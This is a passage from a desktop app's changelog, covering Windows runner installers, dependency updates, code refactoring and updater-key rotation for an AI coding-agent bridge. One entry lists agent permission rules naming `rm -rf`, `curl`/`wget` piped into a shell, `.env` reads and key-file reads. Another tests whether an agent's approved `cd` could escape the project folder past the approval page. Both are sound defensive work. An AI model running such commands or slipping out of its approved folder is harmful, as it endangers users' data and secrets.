  `plataforma.test.mjs` run the Windows branches on any OS. Whether Codex's own sandbox holds on
  Windows is measured only there, and the proof above now tells a refusal from a command that
  did not run.
- **The Windows runbook gains the engines** (`docs/roteiro-validacao-windows.md`, step 7).
  - Step 0 installs and logs in the Claude Code and Codex CLIs.
  - Step 7 installs each runner, from the button or `install.ps1`, and runs a turn on each.
  - It checks that *Parar* leaves no `node.exe` behind, and that no console window opens.
  - Codex's result is one of three written-down cases: it runs; its sandbox does not hold; or
    the proof cannot run.
  - The "no Windows path" gap is closed, and the one unknown left is named: whether Codex's
    sandbox holds on Windows. The app-server's `windowsSandbox/readiness` and
    `windowsSandbox/setupStart`, read from its schema, are what the runner would call if it
    does not.

## 1.6.57 - on Windows the app runs the runners that install.ps1 installed, as node with the .mjs

This is the second half of the owner's "Sim, precisa dos dois no Windows". 1.6.56 installs the
runners, and this version makes the app use them. Nothing changes on Linux or macOS.

- **An engine is a launch now, not a binary** (`Lancamento`, in `code_bridge/motores.rs`): the
  program, and what goes before the engine's own arguments.
  - On Windows, a runner installed by `install.ps1` is
    `node %LOCALAPPDATA%\shvia-<runner>\<runner>.mjs`, run directly.
  - The app never spawns the `.cmd` the installer leaves for terminals. "Parar" kills the child
    the bridge started; with a `.cmd` that child is `cmd.exe`, and `node` would keep the session
    running.
  - The install folder wins over the `where` search for the same reason: `where` would find
    that `.cmd` if its folder were on PATH.
- **The session `spawn`, `engineStatus` and both model catalogues go through the launch**, so
  they cannot pick different programs. `engineStatus` shows the runner's path, never node's.
- **The absence messages say what to do on Windows**: `install.ps1`, its folder and the Node
  requirement, instead of `install.sh` and `~/.local/bin`.
- **The choice is a pure function, with the machine passed in**, because CI never runs the tests
  on Windows. Its cases are the only place the Windows choice executes before the owner's
  runbook. Reversal measured: with the Windows branch off, the test fails. `cargo test` passes
  139 tests, and clippy `-D warnings` passes on Linux (all targets) and `x86_64-pc-windows-gnu`.
- **The "Instalar runner" button runs `install.ps1` on Windows**, with Windows PowerShell:
  `-NoProfile -NonInteractive -ExecutionPolicy Bypass -File`. The policy applies to that run
  only, and the click is the consent. `install.ps1` travels in the app (`bundle.resources`), and
  `prova:instalador` requires it there. A missing PowerShell answers `powershell_ausente`, beside
  `bash_ausente`. The source ruler that guards the two candidate paths now counts
  `.join(INSTALADOR)`, and checks that the constant names both installers.
- **No process the app starts opens a console window on Windows.** The release build is a GUI
  app (`windows_subsystem = "windows"`). On Windows, a console program started by a GUI app gets
  a console window of its own unless it is created with `CREATE_NO_WINDOW`, and none of the
  app's process starts set it:
  - each `git status` of the Changes tab would flash a black window;
  - an engine session (`anna`, or `node` running a runner) would keep one open for its whole
    life.

  Nobody had seen it, because the app has never run on a Windows machine; it was found by
  reading, while making the runners work there. Every `Command` now comes from
  `processo::comando()`: 34 call sites, tests included, because the flag only exists on
  Windows. A ruler holds that `Command::new(` appears nowhere else. Reversal measured: a raw
  spawn planted in `painel.rs` fails it, with the file and line. `cargo test` passes 140 tests,
  and clippy `-D warnings` passes on Linux (all targets) and `x86_64-pc-windows-gnu`.

## 1.6.56 - the two runners get a Windows installer, proved under PowerShell

The owner answered "Sim, precisa dos dois no Windows" to the panel's `windows-motores` question.
Until now there was no Windows path for the Claude and Codex engines: `install.sh` needs bash,
and the app looks for a `claude-runner.exe` that nothing builds. This version is the first half:
the installers. The app starts using them in the next version (H2b of the queue), so on Windows
the engines still do not appear in the app yet.

- **`claude-runner/install.ps1`** (PowerShell 5.1+) does what `install.sh` does. It copies the
  runner to `%LOCALAPPDATA%\shvia-claude-runner`, runs `npm ci --omit=dev` from the versioned
  lock, and leaves `%LOCALAPPDATA%\shvia\bin\claude-runner.cmd` for a terminal. It proves the
  installed runner loads before it prints ✓. The app will not go through the `.cmd`: stopping a
  `.cmd` stops `cmd.exe` and leaves `node` running.
- **`codex-runner/install.ps1`** does the same for Codex, with `politica.mjs` next door (the
  runner imports `../claude-runner/politica.mjs`) and the schema generated from the installed
  `codex`, or the repository's copy, said out loud.
- Four things were measured while writing them, and each is in the code with its reason:
  - The files are UTF-8 **with** a BOM, or Windows PowerShell 5.1 reads every accent wrong.
  - `[System.Uri]` on a Unix path gives an empty `AbsoluteUri`, so `node` builds the file URL
    itself (`pathToFileURL`).
  - `node` and `npm` are the first candidates that **exist**. A dangling `~/.local/bin/npm` on
    the build machine was found first, and pwsh tried to "open" it. `Test-Path` answers for a
    broken link itself, so a link is judged by its target (nvm-windows uses such links).
  - The `.cmd` names its path through `%LOCALAPPDATA%`, because `cmd.exe` reads the file in
    the OEM code page and a user folder with an accent would break it.
- **`prova:instaladores-ps1`**, a new CI step, runs both installers under pwsh, in a temporary
  `LOCALAPPDATA` whose path has a space and an accent. The cases:
  - Both install.
  - Each refuses a module it does not copy.
  - Without `LOCALAPPDATA` it stops.
  - A broken `node`/`npm` link ahead in PATH does not break it.

  Reversals measured: an installer without its load proof fails the missing-module case, and
  one without the link check fails the broken-PATH case.
- **`prova:instalador`** now also reads the `$Files` line of each `install.ps1`. That makes
  three hand-written lists guarded by one ruler. Reversal: `protocolo.mjs` dropped from the
  Codex list turns it red.
- **`prova:cd` no longer fails on its own cleanup.** The first CI run of #71 (this work, opened
  at 1.6.55) died in the proof's `finally`: `rmSync` threw ENOTEMPTY, because an entry appeared in
  the temporary directory while it was being removed, and the verdict was never printed. The
  cause is not known. Ten measured local runs passed, and no process carrying that directory in
  its environment was alive after the runner exited (probed at 0, 50, 200 and 1000 ms). The
  cleanup now retries, and a leftover directory is a warning. What the proof measures did not
  change.

## 1.6.55 - the permission lists follow repodocs: five commands move to ask, seven rules leave deny

`rm -rf` and `curl`/`wget` piped into a shell leave `deny` and now ask for confirmation.
Reading `.env`/`.env.*`, `git push --force`/`-f`, `git reset --hard` and `git clean -fd`
leave `deny`. Key reads (`*.pem`, `*.key`, `*.p8`, `*.p12`, `*.pfx`) stay blocked. The
owner's decision on 24/09/2026, replicated from repodocs 1.17.0 (ADR-028).

## 1.6.54 - release.sh comes from repodocs again, and --latest goes to the version version.md names

The owner answered "Aplica só no desktop" to the panel's `repodocs-no-desktop` question: bring the
repodocs standard (1.16.0) to this repository through its own flow (PR, CI, landing), and not
through `fleet.sh --apply`, which commits straight into the main checkout. `fleet.sh check` named
three differences here, and each one is a commit of this version.

- **`tools/release.sh` is the standard's again.** This copy predated repodocs 1.9.1. Two fixes come
  with it. In a fork, the Release goes to `origin`'s repository and not to whatever `gh` guesses;
  this repository is not a fork. The one that matters here is the other: `--latest` goes to the
  version `version.md` names, not to the last Release a run happens to touch. A backfill that
  starts while `version.md` says N and finishes after a push moved it to N+1 no longer leaves the
  badge on N. The file now carries the `repodocs:tool` provenance line, so the next
  `fleet.sh hooks` knows it may rewrite it.
- **The four echo blocks are regenerated in `CLAUDE.md` and `AGENTS.md`**, with `fleet.sh`'s own
  `stamp_block` and in its order. `QUEUE-RULE` and `LANGUAGE-RULE` arrive for the first time. The
  language section was not missing: it lived *inside* the `RELEASES-RULE` markers, a copy from
  before the standard split it out. Stamping only `LANGUAGE-RULE` would have left the section
  twice. `RELEASES-RULE` was regenerated too, and each file has one language section.
- **The local commit standard says English.** Its rule 3 still said "Mensagem em **português**",
  against the language block and against every commit since 03/09/2026. It is rewritten in
  English, with real subjects from this log as its examples.


## 1.6.53 - dev.shvia.org is live, and the doc says what it is before anyone tests against it

`docs/arquitetura.md` said the owner was creating `dev.shvia.org` and that it did not resolve
yet (23/09). It has been live since 24/09/2026, so "Pointing the app at DEV" now says what a
tester needs to know first. It is a copy of production data, with every encrypted credential
cleared, so BYOK keys are entered again there. The integrations that act outside are off,
registration is closed, and no scheduler runs. It runs `master` unless a branch was put there
with `shvia-dev-atualizar <branch>` on the host. How to point the app at it did not change.

## 1.6.52 - the glib advisory's ignore is measured again: nothing uses the flaw, and webkit2gtk holds the fix

GitHub's Dependabot alert #1 (GHSA-wrw7-89jp-8q8g, `RUSTSEC-2024-0429`, moderate) is the glib
advisory that `deny.toml` ignores. Its two claims were read again, against the code and the
registry.

- **"We never iterate a Variant" holds, now measured wider.** The unsound impl is
  `VariantStrIter`, and `Variant::array_iter_str` builds it. Neither name appears in our code or
  in any of the 392 packages of the Linux tree. The control: the same search finds it in three
  files of glib itself. Our only glib use is still `glib::prelude::*` for the WebView signal
  handlers.
- **"The fix only arrives with Tauri's move to gtk4" went stale.** gtk3-rs published gtk 0.19.0
  on 2026-09-08, on glib 0.22, which is patched. What still holds glib at 0.18 is webkit2gtk-rs.
  Its newest release is 2.0.2, on glib ^0.18, and wry pins it exactly (`=2.0.2`, still so in wry
  0.57). Tauri's newest is 2.11.6, the one here. So there is still no bump to make, but what to
  watch for is now a webkit2gtk release on gtk 0.19, not gtk4.

The comment says both, with the date. Whether the GitHub alert is dismissed or left open as the
reminder is the owner's question in the panel (`glib-alerta`). `cargo deny check`: all four ok,
and the ignore still matches (no `advisory-not-detected`).

## 1.6.51 - a cd out of the project does not reach the next command, proved with the real SDK

1.6.48 read a line of the Agent SDK's changelog as a gap: "a `cd` made by the agent now persists
across turns". The page decides a Bash card by its text. In its default Auto mode it approves by
itself a `confirm` card it judges "inside the project", and a relative path reads as inside. So
at the `manual`/`edit` levels, `cd /etc` (approved) and then `cat hosts` would read /etc/hosts
while the page read it as inside the project.

Measured end to end, it does not happen, for two reasons of the SDK's:

- **After a command that leaves the allowed directories, the SDK puts the shell back in the
  project, and says so**: "Shell cwd was reset to <project>". The next command runs in the
  project, even in the same turn. The code is in the 0.3.278 binary
  (`tengu_bash_tool_reset_to_original_dir`), beside the switch that turns it into "always go
  back" (`CLAUDE_BASH_MAINTAIN_PROJECT_WORKING_DIR`).
- **The runner opens each turn with `resume`, and the cwd starts from `cwd` again.** The SDK's
  change is about the turns of one streaming session, which the runner does not use. Inside the
  project, `cd sub` reaches the next command of its turn and not the next turn.

The page's side was measured with its own functions: `approvalPlan` and what it calls, sliced
from SHVIA-WEB's `code-mode.js` as of 2.110.452. It asks for the `cd` out of the project, and
approves the `pwd` after it by itself. That `pwd` ran in the project.

**`prova:cd` holds it** (`scripts/prova-cd-volta-para-o-projeto.mjs`, a new CI step). It runs
the real runner at `manual` and the real SDK binary against a local stand-in for the Messages
API that scripts the model. Nothing leaves 127.0.0.1 and no tokens are spent. It approves every
card and reads where each `pwd` ran. It fails when:

- the `cd` card does not show its target to the page;
- the command after an approved `cd` out of the project runs outside it;
- the SDK stops saying it reset the shell;
- a turn starts outside the project.

A control rules out the vacuous pass: `cd sub` must reach the next command. Otherwise an SDK that
kept no `cd` at all would pass everything for the wrong reason. It is the first CI step that
installs the runner's SDK, so the weekly Dependabot bump of the SDK is measured by it. It takes
under 2 s after the `npm ci`. Locally, without `claude-runner/node_modules`, it prints NOT
MEASURED and exits 0; in CI it exits 1.

Reversals, measured:

- `CLAUDE_BASH_MAINTAIN_PROJECT_WORKING_DIR=1` (the SDK resets after every command) fails on the
  control. `cd sub` did not reach the next command, and the reset notice is gone.
- Giving the runner the project's parent in `additionalDirectories` lets the `cd` out persist.
  `pwd` ran in the outside folder, and the proof failed on that line. The next turn still
  started in the project, so that check stands on its own.
- Not reversed: a turn that starts outside the project. Producing one would take changing how
  the runner opens turns.

`politica.mjs` says it where the Bash preview is built, in the comment on `previa`. The 1.6.48
entry now points here.

## 1.6.50 - the Windows build script decides before building what the bundler would only say at the end

The Windows validation runbook (1.6.44) named two gaps in `build-local.ps1` and worked around both
with a hand-set `TAURI_CONFIG`. Tauri refuses a missing `bundle.externalBin`, so `-NoAnna`, or no
`anna` on PATH, failed the build at its end. `build-local.sh` has handled that since 1.6.24. And
without the updater key the bundler failed at the end of the bundle, where `build-local.sh`
checks the key before compiling. There was no PowerShell here to prove a fix, so it waited.
Now the portable PowerShell 7.6.6 (SHA256 checked against the release's `hashes.sha256`) runs
the proof locally, and CI's ubuntu runner has `pwsh`.

- `Resolve-UpdaterKey`: `TAURI_SIGNING_PRIVATE_KEY` from the environment, or
  `~\.shvia\updater.key` + `updater.pass`, the files `build-local.sh` reads (the password is the
  first line, as there). Checked **before** `npm ci`. Missing without `-NoSign`: refused in the
  first second. Missing with `-NoSign`: a test build without updater artifacts, said out loud.
- `Get-TauriConfigOverride`, after the anna step: no `anna-<triple>.exe` staged gives
  `externalBin: []`, and no key with `-NoSign` gives `createUpdaterArtifacts: false`. A
  `TAURI_CONFIG` the person set is respected as it is.
- `scripts/prova-build-local-ps1.mjs` (`npm run prova:ps1`, a CI step) checks three things: the
  script parses; no function is called at script level before its definition (the parser does not
  catch that, and this version's first draft had exactly that); and 8 cases of the two functions
  against temp dirs. Reversals measured: without the `externalBin` line two cases fail, and with
  the functions defined after their first use the order check fails. Without `pwsh` it prints NOT
  MEASURED locally and fails in CI.
- The Windows runbook's step 1 is now `.\build-local.ps1 -NoAnna -NoSign`, and the two gaps are
  marked fixed. This is still unmeasured on a real Windows machine: the owner's validation is the
  first run.

## 1.6.49 - Dependabot stops proposing the WebView crates matched to wry, because moving one alone breaks the build

The owner asked to resolve the open PRs. Measuring the seven majors Dependabot proposed found two
that cannot land. `windows` 0.62 (#51) and `webview2-com` 0.39 (#52) are the crates the Windows
bridge passes to wry, and `src-tauri/Cargo.toml` already says those versions are **matched to
wry**: the types only unify on the version wry resolves. Measured on `x86_64-pc-windows-gnu`,
`windows` 0.62 alone gives 4 errors, `webview2-com` 0.39 alone gives 8, and together the lock
holds two `webview2-com` versions and `windows_ipc.rs:88` does not compile. Neither PR had run
the Windows job: both predate 1.6.37.

- `.github/dependabot.yml` ignores every crate of the three per-OS dependency sections
  (`webkit2gtk`, `javascriptcore-rs`, the three `objc2*`, `webview2-com`, `windows`), with the
  reason and the measurement. They move by hand, with tauri/wry. `Cargo.toml` says so above those
  sections.
- `prova:dependabot` now also fails when a crate of those sections is missing from the ignore
  list, so the list cannot fall behind a new matched crate. Reversal measured: removing
  `webview2-com` from the list turns it red.
- #51 and #52 are closed with the measurement.
- **`base64` 0.23 (#50).** Our two uses (`STANDARD.encode`/`decode`, `dialogos.rs`) are unchanged.
  0.23.1 was already in the tree through another crate, so the lock moves one line. Measured:
  `cargo test` (137), clippy `-D warnings` on Linux and `x86_64-pc-windows-gnu`, `cargo deny`
  (all four ok).
- **`vite` 8.3.0 (#47)**, exactly as proposed. It needs Node `^20.19.0 || >=22.12.0`; CI runs 22,
  and `docs/build.md`'s prerequisite now says so. Measured: `npm ci`, `npm run build` (the bundle
  still carries the shell's four server commands), and the dev server that `tauri dev` uses
  answers HTTP 200 and serves `src/main.ts`.
- **`typescript` 7.0.2 (#48)**, the native compiler, with the `~7.0.2` range the PR proposed.
  Measured: `tsc --noEmit` is clean, and a control run with an injected type error is refused
  (TS2322). `npm run build` (`tsc && vite build`) passes.
- **`actions/checkout` v7.0.1 (#44)** in the three workflows, including `release.yml`, which was on
  v5.1.0 (repodocs moved its own release workflow to v7 in 1.14.15). The SHA was verified against
  the tag. The PR's own CI ran all three jobs green, and this PR's CI runs the new pins.
- **`actions/setup-node` v7.0.0 (#43)** in `ci.yml` and `plataformas.yml`, SHA verified against the
  tag, same measurement.

## 1.6.48 - the patch and minor updates Dependabot proposed land as versioned commits

The owner asked to resolve the open branches and PRs. Dependabot's patch/minor proposals are
dependency hygiene, which this repository's loop may land without asking. Each lands as one
versioned commit per ecosystem, never as a merge of the PR (the rule from 1.6.35).
The entry was first written as 1.6.47. Another session landed its own 1.6.47 on master while
this was in CI, so it lands as 1.6.48 (PR #63 closed, rebuilt on the new master).

- **Cargo, 10 crates (`#49`):** `tauri` 2.11.6, `tauri-plugin-opener` 2.5.5, `tauri-plugin-dialog`
  2.7.3, `tauri-plugin-notification` 2.4.0, `tauri-plugin-single-instance` 2.4.5,
  `tauri-plugin-updater` 2.12.0, `serde` 1.0.229, `serde_json` 1.0.151, `uuid` 1.26.1, `time`
  0.3.55. They were applied with `cargo update --precise` on today's lock, not taken from the PR
  branch, which was cut before 1.6.36's `serde_with` fix. The updater's changelog was read
  first, because the updater is the one thing this product cannot undo. 2.12.0's breaking change
  removes `allowDowngrades` from the **JS** `check` command, a hardening. This app never uses
  the JS updater API, and its capabilities grant none. The exact `time` pin moves to `=0.3.55`,
  measured compatible with `cookie` 0.18.1. Measured: `cargo test` (137 passed), clippy
  `-D warnings` on Linux and `x86_64-pc-windows-gnu`, `cargo deny check` (all four ok).
- **`serde_with` 3.23.0 (`#39`)**, the version Dependabot's security PR proposed. The advisory
  was already closed by 3.21.0 in 1.6.36; this is the minor move that resolves the PR. The cost
  is in the tree: `darling` 0.24 and a third `syn` (1, 2 and 3 now coexist), paid in compile
  time. Measured the same way, all green.
- **`@tauri-apps/cli` 2.11.5 (`#46`)**, lock only. The `^2` range is kept, as Dependabot's PR did.
  The lock diff is the same 94 lines as the PR's. Measured: `npm ci`, `tauri --version` answers
  2.11.5, and `npm run build` passes.
- **`@anthropic-ai/claude-agent-sdk` 0.3.278 in the runner (`#45`)**, exactly the version the PR
  proposed and tested. npm would have picked 0.3.281, which is left for next week's proposal. Its
  changelog (0.3.259–0.3.278) has nothing that breaks the runner's calls. Two changes touch
  things of ours:
  - A `Stop` hook that times out now counts as "no decision" instead of a failure. That is what
    the Run's D7 already assumes.
  - **A `cd` made by the agent now persists across turns.** Before, the shell went back to the
    project at each new user message; within one turn it already persisted.
  Measured with the policy: at the `auto` level Bash was already allowed wholesale (only network,
  destructive and protected paths are `always`), so nothing new opens there. At `manual`/`edit`
  with the page in Auto, a relative path in a later turn can now refer to where an approved
  `cd` went while reading as "inside the project". That is queued to be measured end to end with
  the page. **Measured in 1.6.51: it does not happen** — the shell goes back to the project after
  a command that leaves it, and the runner's turns are `resume`s. See 1.6.51.
  Measured: the SDK loads (`query` is exported), and `prova:politica`, `prova:runner`,
  `prova:runner-version` and `prova:instalador` pass.

## 1.6.47 - the repository stops choosing the model

`CLAUDE_CODE_SUBAGENT_MODEL` leaves `.claude/settings.json`. The model is now the user's
choice, made with `/model`, and a subagent inherits it: by default Claude Code gives a
subagent the session's model, and this variable was the only thing making it different —
with the session on Opus 5.5, subagents were measured on Opus 5, because the variable names
the `opus` alias and the alias still resolves through the organization's managed pin.

`.codex/config.toml` stops exporting the pin into the shells Codex opens.

`.claude/README.md`, `README.md`, `README_br.md` stop(s) describing a model profile.

Rule and measurement: repodocs ADR-027.

No test: configuration and documents. Checked that the file parses and that repodocs
runbook §7's check is silent here.

## 1.6.46 - the model pin leaves .claude/settings.json

`"model": "opus[1m]"` and the `ANTHROPIC_DEFAULT_OPUS_MODEL` env pin are gone.
The window suffix was a version pin in disguise — the 1M variant existed only for the
previous Opus, so every session was born on it while the catalog already offered the
newer one. The env var is worse than a pin: it redefines what `opus` means for
everything that reads it, the model picker included.

It unblocks nothing on its own: the deciding layer is the account's server-managed
settings, which outrank every local file. Rule, measurement and what to write instead
(`"model": "opus55"`, the version named): repodocs ADR-026.

No test: two JSON keys and a comment. Checked that the file still parses.

## 1.6.45 - microphone and image paste on Linux are re-measured, and the rest is a two-minute check

ADR-008 (30/06) recorded that on WebKitGTK the microphone does not capture and an image does not
paste. Two days later, **0.4.8 added a paste bridge**, and nobody measured again. The docs said
"does not work" for three months. The owner answered "re-measure, and work around it if it
fails".

- `scripts/sonda-webkitgtk.py` measures what needs no person. It runs an offscreen WebView (no
  window) with the app's settings, on the server's origin, denying every permission: the
  microphone is never opened and the clipboard is never touched. On WebKitGTK **2.52.6** it
  finds a secure context, `getUserMedia`, an `audioinput` and a `videoinput`,
  `navigator.clipboard.read` and `ClipboardItem`. A synthetic `paste` carrying an image `File`,
  which is the bridge's second half, reaches the listener with its `image/png` item.
- Two false readings were caught on the way. `gst-inspect-1.0` is not installed, so it reported
  every GStreamer capture element as absent. Through GObject introspection, `pulsesrc`,
  `pipewiresrc` and `autoaudiosrc` are installed. And a control run with the app's settings at
  their defaults gives the same result: in 2.52.6 exposure no longer depends on those settings.
- `docs/roteiro-microfone-e-colar.md` is what needs a person, two minutes: a real Ctrl+V of an
  image and five seconds of speech. It also carries the native workarounds if either fails.
  ADR-008 gains a dated note, and `docs/funcionalidades.md` and the state note say
  "unverified" instead of "does not work". `docs/README.md` indexes the runbook.

## 1.6.44 - the owner's Windows validation has a runbook, and it names three gaps found writing it

The owner answered "I'll do it — send the runbook". Windows compiles since 1.6.8, and CI
cross-checks the GNU target since 1.6.37, but the real build is MSVC and it has **never run on a
Windows machine**. `docs/roteiro-validacao-windows.md` is a 45-minute pass with an expected
result per step. It covers the build, install (SmartScreen expected), streaming, the tray and
menus, notifications (no badge, by design), Diagnóstico, the Code mode's WebView2 bridge and the
three engines, and ends in a report table.

Three gaps surfaced while checking each step against the code, and the runbook names them:

- **`build-local.ps1` lacks the 1.6.24 fix.** Tauri refuses a missing `bundle.externalBin`, so
  `-NoAnna` (or no `anna` on PATH) fails the Windows build at its end. The runbook's
  `TAURI_CONFIG` line works around it. The fix belongs in the script, measured on Windows (no
  PowerShell here to prove it).
- **`build-local.ps1` has no updater-key preflight.** Without the key, the release build fails
  at its end. Validation builds skip updater artifacts through the same `TAURI_CONFIG` line.
- **The Claude and Codex engines have no Windows path.** Their runners install through a bash
  `install.sh`, and the lookup expects `claude-runner.exe`. Whether Windows needs them is the
  owner's call.
- **B9's five runs are prepared** (the owner: "I'll do it this week — send the tasks").
  `docs/code/RUN-ORCHESTRATOR.md` holds the throwaway setup (a clone whose remote is a local bare
  repository, so run 4's push cannot reach GitHub), five prompts across the three engines (long
  progress, a genuine decision, mid-task reports, an irreversible push, and a build-and-test),
  how to read the decisions list, and a sheet counting **false continues** and **needless
  asks**. It also proposes a reading for Q5, which stays open until the sheet is filled.
  `RUN-20260910.md` B9 points to it.
- `docs/README.md` indexes both runbooks. The macOS job of this PR went red on
  `todo_doc_e_alcancavel`: a `.md` in `docs/` that no index links is refused, and
  `roteiro-validacao-windows.md` had no link. The check before this commit ran only the docs
  and version proofs, not `cargo test`, which is where that ruler lives.

## 1.6.43 - the owner's product answers close the open decisions in the state note

Four questions sat in `.continue/estado-atual.md` as "Decisões em aberto" since the first weeks,
three of them also in `.continue/escopo-projeto.md` §7. The owner answered all of them on the
decision panel on 23/09/2026. They are recorded where each one applies:

- **Online-only is acceptable** ("Aceitável — documenta"): the README's signed trade-off, in
  both languages, says it is confirmed and that no offline mode is planned.
- **Only the Apple certificate** ("Só Apple"): `docs/build.md` replaces "Pendente: Windows
  Authenticode EV" with the decision (Windows ships unsigned, and SmartScreen's warning is the
  known cost) and documents **E14**, the trap waiting for the day a certificate exists.
  `build-local.ps1` makes the updater `.sig` in `tauri build` and only then lets `signtool`
  rewrite the installer, so a signed installer would carry an updater signature over bytes
  that no longer exist. The fix (`bundle.windows.signCommand`) waits for a certificate and a
  Windows machine.
- **Screens of its own** ("Pode ter telas próprias"): **ADR-035**. The desktop may have screens
  in its local shell (`src/`). The default: a screen about this machine is a candidate for the
  desktop, and a screen about the account's server data stays in SHVIA-WEB. Nothing that exists
  moves because of it. ADR-002, which left "Forma B" open for desktop-only screens, points to it.
- **The DEV URL** (`dev.shvia.org`, which the owner is creating; it did not resolve on 23/09):
  `docs/arquitetura.md`, "Pointing the app at DEV". There are two routes, the server form's
  **trocar** or `server.json` in the config directory (per-OS paths), and the way back to
  production. It also says what changes while DEV is set: both hosts internal, DEV's own login,
  and updates still from production.
- **The directory case** (`SHVIA-DESKTOP` here, `shvia-desktop` on GitHub): no action, by the
  owner's choice.
- Both notes keep the questions as they were asked, answered in place. The state note's header
  and "Onde estamos" move to 1.6.43.

## 1.6.42 - pre-push is regenerated from repodocs 1.14.17, and a push is judged by the commit it publishes

`tools/git-hooks/pre-push` was a copy from before repodocs `1.9.2`: it never read what git
sends on stdin and always took the version from the **working tree**. It refused twice on
23/09. Pushing `1.6.5` to `master` from a checkout at `1.6.3` was refused although the commit
was right, and a push that only **deleted** a branch was refused with "1.6.7 is already on
master". The owner chose "fix it in repodocs, for the fleet" (`samirhvbr/repodocs#2`, released
as `1.14.17`). The template there now reads the version with `git show <pushed sha>:version.md`
and skips a push that does not update `master`.

- The hook is regenerated the way `tools/fleet.sh hooks` does it: the template with
  `HOOK_ESCAPE_VAR` set to this repository's (`REPODOCS_NO_HOOK`, kept). It is identical to the
  template except for that line.
- Measured with real pushes against a local bare remote, one fresh repository per case: the new
  hook gets all 7 cases right. The copy it replaces refused a push from a checkout at another
  version, a branch deletion, a tag and a topic branch, and let through a duplicate version
  when the tree held an uncommitted bump.
- Still different from the standard in `fleet.sh check` (fleet rollouts the owner schedules, not
  this item): `tools/release.sh`, and the `QUEUE-RULE`/`LANGUAGE-RULE` echo blocks.

## 1.6.41 - the bridge starts its split by subject: the folder panel moves to its own module

`src-tauri/src/code_bridge.rs` had grown to 3,760 lines (1,915 on 07/09): dispatch, the page shim,
the agent session, the engines, the Claude login, the fence, the native dialogs and the folder
panel, with 17 test modules between them. The owner chose "split it now". The plan: one subject
per commit, the suite green after each, and the source rulers (`include_str!`) moving with the
code they check. `code_bridge.rs` stays the parent. It keeps the dispatch (`handle_message`) and
what every part shares (`reply`, `fora_da_ui`, `saida_com_prazo` and its deadlines). Paths used
from outside (`code_bridge::reply`, `::Sidecars`, `::engine_status`, …) do not change.

- `code_bridge/painel.rs`: `git status`, the file tree, a file's diff and a file read, the capped
  readers (`ler_no_maximo`, `ler_escolhido`), and their three test modules. 580 lines, moved
  unchanged except for visibility (`pub(super)`). 137 tests before and after, and clippy
  `-D warnings` clean on Linux and `x86_64-pc-windows-gnu`.
- `code_bridge/cerca.rs`: the Code mode fence (`pasta_autorizada`, the authorized folders, the
  dialog's gesture that grants one) and the device-local project→folder bindings, with
  `tests_cerca`. 195 lines.
- `code_bridge/shim.rs`: the JS shim (`BRIDGE_JS`, what `window.__shviaCode` is) and the
  session's capability token. 207 lines. `bridge_token`, `inject_token` and `BRIDGE_JS` are
  re-exported (`pub use`), so `lib.rs` keeps its paths.
- `code_bridge/dialogos.rs`: the native dialogs (pick a folder, pick files, save a file), the
  last folder each one remembers, and `sanitize_filename` with its tests. 264 lines. The test
  module now sits last in its file (clippy `items_after_test_module`); nothing else moved.
- **Three login rulers now cut only the function they check, and one of them could never
  fail.** `entregar_codigo_nao_espera_o_filho` and `o_codigo_de_login_nao_e_guardado_nem_devolvido`
  sliced the source from `fn entregar_codigo` to the next line starting with `fn `. The split
  moved that next function away, the slice ran into `saida_com_prazo` (which calls `.wait()`),
  and the first ruler went red on code it does not check. `comecar_um_login_cancela_o_anterior`
  sliced up to `fn concluir_login`, which no longer exists, so its slice was the rest of the
  file. That includes the cancel arm of `handle_message`, which also calls `cancelar_login();`.
  Measured: with `cancelar_login()` removed from `iniciar_login`, that ruler stayed green. All
  three now end at the function's own closing brace. Reversal measured: removing
  `cancelar_login()`, or adding `.wait()` to `entregar_codigo`, turns them red.
- `code_bridge/motores.rs`: the engine map (`motor_do_engine`), finding a binary
  (`resolve_bin`, `engine_status`), the model catalogues, the runner's exit codes, the anna
  version, and installing the Claude runner. 531 lines. `tests_motor` is split by subject: 5
  tests stay with the engines, 7 about the login become `tests_login`, and 2 about `Sidecars`
  become `tests_colher`. The last two stay in `code_bridge.rs` until their code moves.
  `engine_status` and `versao_do_anna` are re-exported. The runner-source ruler reads
  `motores.rs` and `../../tauri.conf.json`.
- `code_bridge/login.rs`: the Claude Code login (the slot and its generation, `claude auth
  status`, the URL reader with its deadline, the native confirmation, starting, the code
  hand-off, cancelling) with `tests_confirmacao_do_login`, `tests_login_geracao` and
  `tests_login`. 757 lines. `cancelar_login` is re-exported. The four login rulers read
  `login.rs`. The dialog-order ruler reads `../code_bridge.rs`, where `handle_message` stays.
  Re-measured after the move: removing `cancelar_login()` from `iniciar_login`, or the dialog
  from the arm, turns them red.
- `code_bridge/sessao.rs`: one engine process per window (`Sidecars`), `spawn` with its Run
  flags and server check, `send`, and ending an engine politely, with `tests_encerrar`,
  `tests_run`, `tests_url_servidor` and `tests_colher`. 656 lines. `Sidecars` is re-exported,
  and `kill_label` is `pub(super)` for the dispatch. `notify` and `badge` stay in the parent:
  they are OS hooks, not the session.
- **Where it ended:** `code_bridge.rs` went from 3,760 to 604 lines, and 7 modules of 200 to 763
  lines hold the rest. The test count is 137 before and after every step. `docs/arquitetura.md`
  gains "Where the bridge code lives", and the living docs that pointed at `code_bridge.rs`
  point at the new files.

## 1.6.40 - the updater key rotation is prepared: one declared transition release, signed with the old key

The owner chose "rotate, prepare the transition". The pubkey is compiled into every installed
client, so a rotation takes one release that installed clients still accept, signed with the
**old** key, while it already carries the **new** pubkey. Until now the build could not produce
that release: the key proof and the manifest check (1.6.3, 1.6.21) compare the signing key with
the pubkey in `tauri.conf.json`, and in the transition those differ on purpose. Generating the
key and publishing the transition release are the owner's acts. This version prepares both.

- `--transicao-de-chave` declares the transition release. The key proof and the manifest check
  then compare with `keyid_que_os_clientes_conferem`: the pubkey of the **previous released
  version**, read from the newest version tag (`git show <tag>:src-tauri/tauri.conf.json`), this
  build's own tag excluded. `confere_transicao_de_chave` refuses in three cases: the pubkey did
  not change, the transition already shipped, or the previous pubkey cannot be read (no tags).
- Without the flag nothing changes. An old key after a pubkey change is refused, and the refusal
  now says that this looks like a transition release and names the flag.
- `keyid_da_conf` is the one pubkey parser, for the current config and a released one.
- `docs/build.md`, "Rotating the updater key": the six steps. Generate the pair, commit the new
  pubkey, publish with `--transicao-de-chave`, hold, swap the keys, then publish normally. It also
  states the cost the owner accepted: a client that skips the transition release must be
  reinstalled by hand.
- `scripts/prova-transicao-de-chave.mjs` (`npm run prova:transicao`, a CI step) runs the real
  functions in temp git repositories with a fake Tauri CLI. It covers 12 cases. Reversals
  measured: if the clients' keyid ignores the transition, three cases fail; if an unchanged
  pubkey passes as a transition, two fail. `prova:chaves` now cuts the new helpers along with
